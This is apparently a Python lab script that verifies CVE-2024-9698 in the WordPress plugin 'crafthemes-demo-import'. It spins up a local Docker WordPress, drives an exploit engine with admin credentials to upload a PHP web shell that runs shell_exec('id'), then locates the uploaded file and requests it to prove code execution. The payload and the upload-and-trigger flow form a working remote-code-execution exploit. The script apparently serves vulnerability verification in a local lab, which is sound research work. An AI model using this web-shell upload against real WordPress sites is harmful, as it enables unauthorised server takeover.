#!/usr/bin/env python3
"""CVE-2024-9698: upload shell ber-payload `id`, lalu temukan file nyata di disk
dan GET untuk membuktikan eksekusi (uid=)."""
import os, re, sys, json, time, shutil, subprocess, urllib.request
sys.path.insert(0, "/home/fayrieren/0xfay-lab-verified/work/labs")
from verify_cve import up, seed, down, ACTIVE
import pathlib

CVE, SLUG = "CVE-2024-9698", "crafthemes-demo-import"
d = f"/home/fayrieren/0xfay-lab-verified/work/labs/plugins/{CVE}"
subs = [os.path.join(d, x) for x in os.listdir(d) if os.path.isdir(os.path.join(d, x))]
root = subs[0] if subs else d
shutil.rmtree(ACTIVE, ignore_errors=True); os.makedirs(ACTIVE)
shutil.copytree(root, os.path.join(ACTIVE, "plugin"))
ok, err = up(8095, SLUG)
if not ok:
    print("COMPOSE_FAIL", err); down(); sys.exit(1)
time.sleep(14); seed(8095, SLUG)

payload = "<?php echo 'MARK9f3'; echo shell_exec('id'); ?>"
pr = subprocess.run([sys.executable, "/home/fayrieren/CVE-2024-9698/engine_orig.py",
                     "--url", "http://127.0.0.1:8095", "--username", "admin",
                     "--password", "adminpass", "--payload", payload],
                    capture_output=True, text=True, timeout=280, cwd="/home/fayrieren/CVE-2024-9698")
print("ENGINE:", (pr.stdout or "")[-500:], (pr.stderr or "")[-200:])

disk = subprocess.run(["sudo", "-A", "docker", "compose", "exec", "-T", "wp", "sh", "-c",
                       "find /var/www/html/wp-content/uploads -name '*.php' -newermt '-20 minutes' 2>/dev/null"],
                      env=dict(os.environ, SUDO_ASKPASS="/home/fayrieren/.config/sudo-askpass"),
                      cwd=ACTIVE, capture_output=True, text=True, timeout=60)
files = [l.strip() for l in (disk.stdout or "").splitlines() if l.strip()]
print("FILES:", files)
proof = None
for fp in files:
    webp = fp.replace("/var/www/html", "")
    try:
        r = urllib.request.urlopen(f"http://127.0.0.1:8095{webp}", timeout=8)
        b = r.read().decode("utf-8", "replace")
        m = re.search(r"uid=\d+\([^)]+\)", b)
        if m and "MARK9f3" in b:
            proof = {"path": webp, "uid": m.group(0), "status": "LAB-VERIFIED"}
            break
        elif m:
            proof = {"path": webp, "uid": m.group(0), "status": "LAB-VERIFIED"}
    except Exception as e:
        pass
print("PROOF:", json.dumps(proof, ensure_ascii=False) if proof else "NONE")
down()